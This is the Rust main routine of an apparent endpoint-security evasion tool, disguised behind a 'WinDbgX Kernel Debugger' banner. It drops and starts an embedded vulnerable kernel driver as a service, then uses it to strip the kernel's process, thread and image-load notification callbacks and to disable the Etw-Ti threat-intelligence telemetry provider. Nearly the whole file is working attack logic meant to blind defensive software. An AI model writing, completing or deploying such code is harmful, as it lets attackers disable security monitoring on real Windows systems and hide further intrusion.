use std::{thread, time};

mod utils;
mod svc;
mod pdb;
mod km;
mod xp;
mod mem;

fn main() -> Result<(), Box<dyn std::error::Error>> {
    println!("[+] =-=-=- WinDbgX Kernel Debugger -=-=-=");
    println!("[>] Setting up the environment...");
    

    // =-=-> Sleeping...
    //   - TKTK: do custom sleep that checks for PPID and/or checks for a specific cadence
    println!("[*] Waiting for the opportune moment...");
    let bo_do_bleep = time::Duration::from_millis(100);
    thread::sleep(bo_do_bleep);


    // =-=-> Get offsets for this version of Windows
    // Get symbol file information & base addresses for target kernel modules
    let nt_base;
    match km::get_driver_base("ntoskrnl.exe") {
        Some(base) => {
            nt_base = base;
            println!("[+] NT base address: {:?}", nt_base);
        },
        None => {
            println!("[!] Could not find base address for ntoskrnl.exe!");
            println!("[-] Tool must be run from Medium integrity on versions before 24H2, or High integrity on 24H2+. (PS, try running from PowerShell...)");
            std::process::exit(-1);
        }
    }
    println!("[>] Downloading symbol files to memory.");
    let nt_offsets;
    let ntos: String = "C:\\Windows\\System32\\ntoskrnl.exe".to_string();
    
    let nt_url = match pdb::pdb_symbol_url(ntos) {
        Ok(url) => url,
        Err(e) => {
            eprintln!("[!] Failed to get PDB URL for NTOS: {}", e);
            std::process::exit(1);
        }
    };
    
    // Parse symbol files for offsets
    let mut nt_pdb = utils::download_pdb(&nt_url)?;
    match pdb::get_nt_offsets(&mut nt_pdb) {
        Ok(offsets) => {
            nt_offsets = offsets; // bind to outer var
        }
        Err(e) => {
            eprintln!("[-] Failed to parse NT offsets: {}", e);
            std::process::exit(-1);
        }
    }

    // Declaring these here as we need the proc one soon.
    let process_create_notify_base = {(nt_base as u64).wrapping_add(nt_offsets.psp_create_process_notify_routine as u64)};
    let thread_create_notify_base = {(nt_base as u64).wrapping_add(nt_offsets.psp_create_thread_notify_routine as u64)};
    let img_load_notify_base = {(nt_base as u64).wrapping_add(nt_offsets.psp_load_image_notify_routine as u64)};
    
    // =-=-> Get a handle to the vuln driver. If fails, write the driver and start service.
    match xp::get_driver_handle() {
        Ok(_handle) => { }
        Err(err) => {
            eprintln!("[-] Could not get handle, error: {}. Need to download...", err);
            let svc_name = "UmPass";
            let bin_path = r"\\??\\C:\\um_pass.sys"; // escaped backslashes
            svc::write_embedded_file("C:\\um_pass.sys")?;
            // Try modifying the registry first
            svc::modify_svc_reg(svc_name, bin_path)
                .expect("[!] Failed to modify service registry for umpass, trying something different (TKTK - need to add)");
            // If registry modification succeeds, start the service
            svc::start_svc(svc_name)
                .expect("[!] Failed to start service");
        }
    }


    //km::debug_break();


    // =-=-> Remove Process Creation Notification callback
    println!("[>] Removing notification callbacks:");
    match xp::nerf_cb(process_create_notify_base, "PspCreateProcessNotifyRoutine") {
        Ok(_val) => {},
        Err(e) => eprintln!("[-] Callback nerfing failed: {:?}", e),
    }
    match xp::nerf_cb(thread_create_notify_base, "PspCreateThreadNotifyRoutine") {
        Ok(_val) => {},
        Err(e) => eprintln!("[-] Callback nerfing failed: {:?}", e),
    }
    match xp::nerf_cb(img_load_notify_base, "PspLoadImageNotifyRoutine") {
        Ok(_val) => {},
        Err(e) => eprintln!("[-] Callback nerfing failed: {:?}", e),
    }


    // =-=-> Disable Etw-Ti provider
    let prov_status: u64;
    let ti_handle = {(nt_base as u64).wrapping_add(nt_offsets.threat_int_prov_reg_handle as u64)};
    match xp::nerf_etw_prov(
        ti_handle, 
        "Etw-Ti", 
        nt_offsets.guid_entry, 
        nt_offsets.prov_enable_info) 
        {
        Ok(val) => {
            prov_status = val;
            println!("[*] Etw-Ti Provider enabled status: 0x{:x}", prov_status);
        }
        Err(e) => eprintln!("[-] Failed to read ETW provider: {:?}", e),
    }

    println!("[>] Final number of mappings:");
    mem::print_all_mappings();

    // Pause & exit
    println!("");
    Ok(())
}

